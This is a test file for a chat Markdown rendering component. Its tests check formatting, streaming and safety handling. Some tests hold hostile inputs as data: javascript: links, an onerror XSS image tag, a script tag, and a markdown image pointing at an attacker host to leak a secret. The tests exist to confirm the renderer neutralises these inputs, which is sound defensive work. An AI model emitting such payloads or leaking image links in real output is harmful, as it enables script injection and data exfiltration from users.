import { module, test } from 'qunit'
import { setupRenderingTest } from 'test-app/tests/helpers'
import { render, settled } from '@ember/test-helpers'
import { tracked } from '@glimmer/tracking'
import { a11yAudit } from 'ember-a11y-testing/test-support'
import { CodeBlockHarness } from '@ember-joinery/code-block/test-support'
import { Markdown } from '@ember-marquetry/chat'
import { MarkdownHarness } from '@ember-marquetry/chat/test-support'

const document = [
  '## Orders',
  '',
  'Some **bold**, *soft*, ~~old~~ and `code` text, a [link](https://example.com/a).',
  '',
  '- one',
  '- two',
  '',
  '1. first',
  '',
  '> A quote',
  '',
  '---',
  '',
  '| Name | Total |',
  '| :--- | ----: |',
  '| Ada | 3 |',
  '',
  '```ts',
  'const a = 1',
  '```',
].join('\n')

module('Integration | chat | Markdown', function (hooks) {
  setupRenderingTest(hooks)

  test('it renders the blocks and the inline parts with components', async function (assert) {
    await render(<template><Markdown @text={{document}} /></template>)
    const markdown = new MarkdownHarness()

    await markdown.textOf('h2').should.equal('Orders')
    await markdown.textOf('p strong').should.equal('bold')
    await markdown.textOf('p em').should.equal('soft')
    await markdown.textOf('p del').should.equal('old')
    await markdown.textOf('p code').should.equal('code')
    await markdown.attributeOf('a', 'href').should.equal('https://example.com/a')
    await markdown.textOf('a').should.equal('link')
    await markdown.attributeOf('a', 'rel').should.equal('noopener noreferrer')
    await markdown.countOf('ul li').should.equal(2)
    await markdown.textOf('ol li').should.equal('first')
    await markdown.textOf('blockquote').should.equal('A quote')
    await markdown.countOf('hr').should.be.above(0)
    await markdown.countOf('table th').should.equal(2)
    await markdown.countOf('table td').should.equal(2)
    const code = new CodeBlockHarness()
    assert.deepEqual(
      code.lines.map(line => line.text),
      ['const a = 1'],
    )
    assert.true(code.isHighlighted)
    await a11yAudit()
  })

  test('a link with a URL that is not safe stays text', async function () {
    const text = 'Click [here](javascript:alert(1)) now.'
    await render(<template><Markdown @text={{text}} /></template>)
    const markdown = new MarkdownHarness()

    await markdown.countOf('a').should.equal(0)
    await markdown.textOf('p').should.include('here')
    await a11yAudit()
  })

  test('@isSafeUrl replaces the URL check', async function () {
    const text = '[a](https://example.com) and [b](https://other.example)'
    const onlyExample = (url: string) => new URL(url).hostname === 'example.com'
    await render(<template><Markdown @text={{text}} @isSafeUrl={{onlyExample}} /></template>)
    const markdown = new MarkdownHarness()

    await markdown.countOf('a').should.equal(1)
    await markdown.textOf('a').should.equal('a')
    await a11yAudit()
  })

  test('an image loads only from a relative URL, unless @isSafeImageUrl permits the host', async function () {
    const text = '![Logo](/logo.png) ![Leak](https://attacker.example/p.png?d=secret)'
    await render(<template><Markdown @text={{text}} /></template>)
    const markdown = new MarkdownHarness()

    await markdown.countOf('img').should.equal(1)
    await markdown.attributeOf('img', 'src').should.equal('/logo.png')
    await markdown.attributeOf('img', 'referrerpolicy').should.equal('no-referrer')
    await markdown.textOf('p').should.include('Leak')

    const images = (url: string) => url.startsWith('https://cdn.example/')
    const cdn = '![Chart](https://cdn.example/chart.png)'
    await render(<template><Markdown @text={{cdn}} @isSafeImageUrl={{images}} /></template>)
    await markdown.attributeOf('img', 'src').should.equal('https://cdn.example/chart.png')
    await a11yAudit()
  })

  test('model text that looks like HTML stays text', async function () {
    const text = 'Hello <img src=x onerror=alert(1)> <b>bold</b>'
    await render(<template><Markdown @text={{text}} /></template>)
    const markdown = new MarkdownHarness()

    await markdown.countOf('img').should.equal(0)
    await markdown.countOf('b').should.equal(0)
    await markdown.textOf('p').should.include('<b>bold</b>')
    await a11yAudit()
  })

  test('while the text streams, a finished block keeps its element', async function (assert) {
    class Stream {
      @tracked text = 'First paragraph.\n\nSec'
    }
    const stream = new Stream()
    await render(<template><Markdown @text={{stream.text}} /></template>)
    const markdown = new MarkdownHarness()

    const first = markdown.elementAt('p')
    await markdown.countOf('p').should.equal(2)
    stream.text += 'ond paragraph.\n\nThird'
    await settled()

    assert.strictEqual(markdown.elementAt('p'), first, 'the first paragraph is the same element')
    await markdown.countOf('p').should.equal(3)

    stream.text = 'A new text'
    await settled()
    // A text that does not continue the old text starts again.
    await markdown.textOf('p').should.equal('A new text')
    await a11yAudit()
  })
})

module('Integration | chat | MarkdownHarness', function (hooks) {
  setupRenderingTest(hooks)

  test('reads the headings, the bold text, the tables, the scripts and the links', async function () {
    const text = [
      '## Notes',
      '',
      'It is **fast** and <script>x()</script> stays text.',
      '[Docs](https://example.com/docs) and [bad](javascript:alert(1)).',
      '',
      '| a | b |',
      '| - | - |',
      '| 1 | 2 |',
    ].join('\n')
    await render(<template><Markdown @text={{text}} /></template>)
    const markdown = new MarkdownHarness()
    await markdown.headings().should.eql(['Notes'])
    await markdown.bold().should.eql(['fast'])
    await markdown.tables().should.equal(1)
    await markdown.scripts().should.equal(0)
    await markdown.links().should.eql(['https://example.com/docs'])
    await markdown.text().should.include('<script>x()</script>')
    await a11yAudit()
  })
})
